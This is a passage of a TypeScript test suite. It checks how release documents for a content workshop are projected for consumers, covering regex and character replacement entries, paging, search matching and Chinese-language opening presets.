    const [release] = fixture().workshopPackage.releases;
    const overview = projectConsumerReleaseContent(projectOrderedReleaseAssets(contentBaseUrl, document), release, document);
    const additionItem = {
      entryId: additionId, kind: 'regex', operation: 'add', ordinal: 0, defaultEnabled: false, label: 'Presentation release',
    };

    expect(overview.entries).toEqual({ items: [additionItem, ...replacementItems], totalCount: 3, truncated: false });
    for (const item of overview.entries.items.slice(1)) {
      expect(item).not.toHaveProperty('ordinal');
      expect(item).not.toHaveProperty('defaultEnabled');
    }
    expect(projectConsumerReleaseEntryPage(packageId, version, document, 1)).toEqual({
      packageId, version, offset: 1, items: replacementItems, totalCount: 3, nextOffset: null,
    });
  });

  it('continues from the last addition through a replacement split across pages', () => {
    const document = replacingDocument(true);
    const ids = Array.from({ length: 79 }, (_, index) => entryId(index + 100));
    const mixed = decodeReleaseDocumentWire({
      ...document,
      entries: {
        ...Object.fromEntries(ids.map(id => [id, document.entries[additionId]])),
        ...Object.fromEntries(Object.entries(document.entries).filter(([id]) => id !== additionId)),
      },
      ordering: { ...document.ordering, regexOrder: ids },
    });
    const first = projectConsumerReleaseEntryPage(packageId, version, mixed, 0);
    expect(first.items.slice(-2)).toEqual([
      expect.objectContaining({ entryId: ids.at(-1), ordinal: 78 }), replacementItems[0],
    ]);
    expect(projectConsumerReleaseEntryPage(packageId, version, mixed, first.nextOffset!))
      .toMatchObject({ items: [replacementItems[1]], totalCount: 81, nextOffset: null });
  });

  it('presents a patch-only release as a non-empty inventory', () => {
    const document = replacingDocument(false);
    const [release] = fixture().workshopPackage.releases;

    expect(projectConsumerReleaseContent(projectOrderedReleaseAssets(contentBaseUrl, document), release, document).entries).toEqual({
      items: replacementItems, totalCount: 2, truncated: false,
    });
    expect(projectConsumerReleaseEntryPage(packageId, version, document, 0)).toMatchObject({
      items: replacementItems, totalCount: 2, nextOffset: null,
    });
  });

  it('details a replacement as its target and ordered patch source, never as a ModalAsset', () => {
    const document = replacingDocument(false);
    for (const [selectedId, target, patch] of [
      [characterReplacementId, packageTarget, characterPatch],
      [regexReplacementId, coreTarget, regexPatch],
    ] as const) {
      const detail = projectConsumerReleaseEntryDetailPage(indexReleaseImages(projectOrderedReleaseAssets(contentBaseUrl, document)), packageId, version, document, selectedId, 0);
      if (detail.presentation !== 'source' || detail.operation !== 'replace') {
        throw new TypeError('Expected a replacement source page');
      }
      expect(detail).toMatchObject({ entryId: selectedId, target, page: { offset: 0, nextOffset: null } });
      expect(detail.page.source).toMatch(/^\{\n {2}"target"/u);
      expect(JSON.parse(detail.page.source)).toEqual({ target, patch });
    }
  });

  it('matches a replacement by its target IDs, never by its own ID or patch body', () => {
    const document = replacingDocument(false);

    for (const query of ['WORKSHOP_CHARACTER_INJECTION', 'daoyuan.core', 'dependency_00', entryId(500)]) {
      expect(releaseDocumentMatchesEntryQuery(document, query)).toBe(true);
    }
    for (const query of [characterReplacementId, 'patched-find-body', 'Patched hidden body', '/worldbook/content']) {
      expect(releaseDocumentMatchesEntryQuery(document, query)).toBe(false);
    }
  });

  it('rejects an addition listed after a replacement and replacements out of entry ID order', () => {
    const document = replacingDocument(true);
    const [release] = fixture().workshopPackage.releases;
    const projection = projectConsumerReleaseContent(projectOrderedReleaseAssets(contentBaseUrl, document), release, document);
    const [addition, first, second] = projection.entries.items;

    expect(zodIssues(() => consumerReleaseContentSchemaV1.parse({
      ...projection,
      entries: { ...projection.entries, items: [first, addition, second] },
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['entries', 'items', 1, 'ordinal'] })]);
    expect(zodIssues(() => consumerReleaseContentSchemaV1.parse({
      ...projection,
      entries: { ...projection.entries, items: [addition, second, first] },
    }))).toEqual([expect.objectContaining({ code: 'custom', path: ['entries', 'items', 2, 'entryId'] })]);
  });
});

describe('opening preset consumer projection', () => {
  it('preserves preset order, defers bodies, and distinguishes colliding runtime IDs', () => {
    const { document, workshopPackage } = fixture();
    const sharedId = document.ordering.regexOrder[0]!;
    const otherId = entryId(999);
    document.openingPresets = {
      [sharedId]: { displayName: '狐族开局', scope: 'complete', values: { mode: 'simple', protagonist: { name: '小琳狐' }, opening: { kind: 'generated', scene: '失忆后在山中醒来。' } } },
      [otherId]: { displayName: '旧友', scope: 'partial', values: { companion: { name: '妞妞' } } },
    };
    document.ordering.openingPresetOrder = [otherId, sharedId];
    const currentPackage = registryAvailablePackageSchemaV2.parse({
      ...workshopPackage,
      releases: workshopPackage.releases.map((release) => ({ ...release, counts: { ...release.counts, openingPresets: 2 } })),
    });
    const assets = projectOrderedReleaseAssets(contentBaseUrl, document);
    const images = indexReleaseImages(assets);
    const overview = projectConsumerReleaseContent(assets, currentPackage.releases[0], document);
    expect(overview.openingPresets).toEqual([
      { entryId: otherId, displayName: '旧友', scope: 'partial' },
      { entryId: sharedId, displayName: '狐族开局', scope: 'complete' },
    ]);
    expect(JSON.stringify(overview)).not.toContain('失忆后');
    const detail = projectConsumerReleaseEntryDetailPage(images, packageId, version, document, sharedId, 0, 'opening-presets');
    expect(detail).toMatchObject({ presentation: 'opening-preset', preset: document.openingPresets[sharedId] });
    expect(projectConsumerReleaseEntryDetailPage(images, packageId, version, document, sharedId, 0)).toMatchObject({ presentation: 'source', kind: 'regex' });
    expect(() => projectConsumerReleaseEntryDetailPage(images, packageId, version, document, entryId(998), 0, 'opening-presets')).toThrow(ReleaseDocumentPresentationError);
    expect(() => projectConsumerReleaseEntryDetailPage(images, packageId, version, document, sharedId, 1, 'opening-presets')).toThrow(ReleaseDocumentPresentationError);
  });

  it('keeps historical v1 release documents readable without an opening section', () => {
    const { document, workshopPackage } = fixture();
    expect(projectConsumerReleaseContent(projectOrderedReleaseAssets(contentBaseUrl, document), workshopPackage.releases[0], document).openingPresets).toEqual([]);
  });
});

describe('legal release inventories and opening search', () => {
  it('presents preset-only complete and partial releases with empty runtime pages', () => {
    for (const preset of [
      { displayName: '完整开局', scope: 'complete', values: { mode: 'normal', protagonist: { name: '魏青', techniques: [{ name: '金察诀', description: '潜行侦查' }] } } },
      { displayName: '局部开局', scope: 'partial', values: { companion: { name: '妞妞', clothing: '青衣' } } },
    ]) {
      const current = fixture();
      const document = decodeReleaseDocumentWire({ ...current.document, entries: {}, openingPresets: { [entryId(999)]: preset },
        ordering: { ...current.document.ordering, worldbookOrder: [], regexOrder: [], openingPresetOrder: [entryId(999)] } });
      const release = { ...current.workshopPackage.releases[0], counts: { ...current.workshopPackage.releases[0].counts,
        worldbookEntries: 0, characterEntries: 0, regexEntries: 0, openingPresets: 1 } };
      assertReleaseDocumentMatchesIndexReleaseV1({ ...current.workshopPackage, releases: [release] }, version, document);
      const overview = projectConsumerReleaseContent(projectOrderedReleaseAssets(contentBaseUrl, document), release, document);
      expect(overview.entries).toEqual({ items: [], totalCount: 0, truncated: false });
      const page = projectConsumerReleaseEntryPage(packageId, version, document, 0);
      expect(page).toMatchObject({ items: [], totalCount: 0, nextOffset: null });
      expect(() => projectConsumerReleaseEntryPage(packageId, version, document, 1)).toThrow(ReleaseDocumentPresentationError);
      expect(zodIssues(() => decodeReleaseDocumentWire({ ...document, openingPresets: {}, ordering: { ...document.ordering, openingPresetOrder: [] } }))).toContainEqual(expect.objectContaining({ code: 'custom', path: ['entries'] }));
      expect(releaseDocumentMatchesEntryQuery(document, preset.scope === 'complete' ? '潜行侦查' : '青衣')).toBe(true);
    }
  });

  it('matches preset text alongside runtime labels without searching structural fields', () => {
    const current = fixture();
    const sharedId = current.document.ordering.regexOrder[0];
    const otherId = entryId(999);
    const document = decodeReleaseDocumentWire({ ...current.document, openingPresets: {
      [sharedId]: { displayName: 'Golden Opening', scope: 'complete', values: { mode: 'hard', protagonist: {
        name: '魏青', appearance: '浅金短发', identity: '执金卫都统', realm: '合体初期', spiritRoot: '锐金灵根',
        techniques: [{ name: '金察诀', description: '潜伏追踪', type: '侦查功法', realm: '圆满', proficiency: 83 }],
        fortunes: [{ name: '暗刃侦运气', description: '破案如神' }],
      }, companions: [{ name: '旧友', backstory: '月下相逢' }], opening: { kind: 'generated', scene: '京城深夜' } } },
      [otherId]: { displayName: '青丘', scope: 'partial', values: { companion: { name: '妞妞', personality: '勇敢' }, opening: { kind: 'fixed', text: '林中晨光' } } },
    }, ordering: { ...current.document.ordering, openingPresetOrder: [sharedId, otherId] } });
    for (const query of [' GOLDEN opening ', '魏青', '浅金短发', '执金卫', '合体', '锐金', '金察诀', '潜伏追踪', '圆满', '破案', '月下', '京城', '妞妞', '林中']) {
      expect(releaseDocumentMatchesEntryQuery(document, query)).toBe(true);
    }
    expect(document.entries[sharedId]).toMatchObject({ type: 'regex', operation: 'add' });
    expect(releaseDocumentMatchesEntryQuery(document, regexContent.scriptName)).toBe(true);
    for (const query of [sharedId, 'protagonist', 'complete', 'hard', 'generated', '83', '不存在', ' ']) {
      expect(releaseDocumentMatchesEntryQuery(document, query)).toBe(false);
    }
  });

  it('accepts styles beyond the unrelated runtime entry cap and keeps bounded pages', () => {
    const current = fixture();
    const styles = Object.fromEntries(Array.from({ length: 4097 }, (_, i) => [`assets/s${i}.css`, '']));
    const document = decodeReleaseDocumentWire({ ...current.document, styles, ordering: { ...current.document.ordering, styleOrder: Object.keys(styles) } });
    const release = { ...current.workshopPackage.releases[0], counts: { ...current.workshopPackage.releases[0].counts, styles: 4097 } };
    assertReleaseDocumentMatchesIndexReleaseV1({ ...current.workshopPackage, releases: [release] }, version, document);
    expect(projectConsumerReleaseContent(projectOrderedReleaseAssets(contentBaseUrl, document), release, document).styles).toMatchObject({ totalCount: 4097, truncated: true });
    const page = projectConsumerReleaseStylePage(packageId, version, document, 4096);
    expect(page).toMatchObject({ totalCount: 4097, nextOffset: null, items: [{ path: 'assets/s4096.css', ordinal: 4096, byteLength: 0 }] });
    expect(() => projectConsumerReleaseStylePage(packageId, version, document, 4098)).toThrow(ReleaseDocumentPresentationError);
  });
});
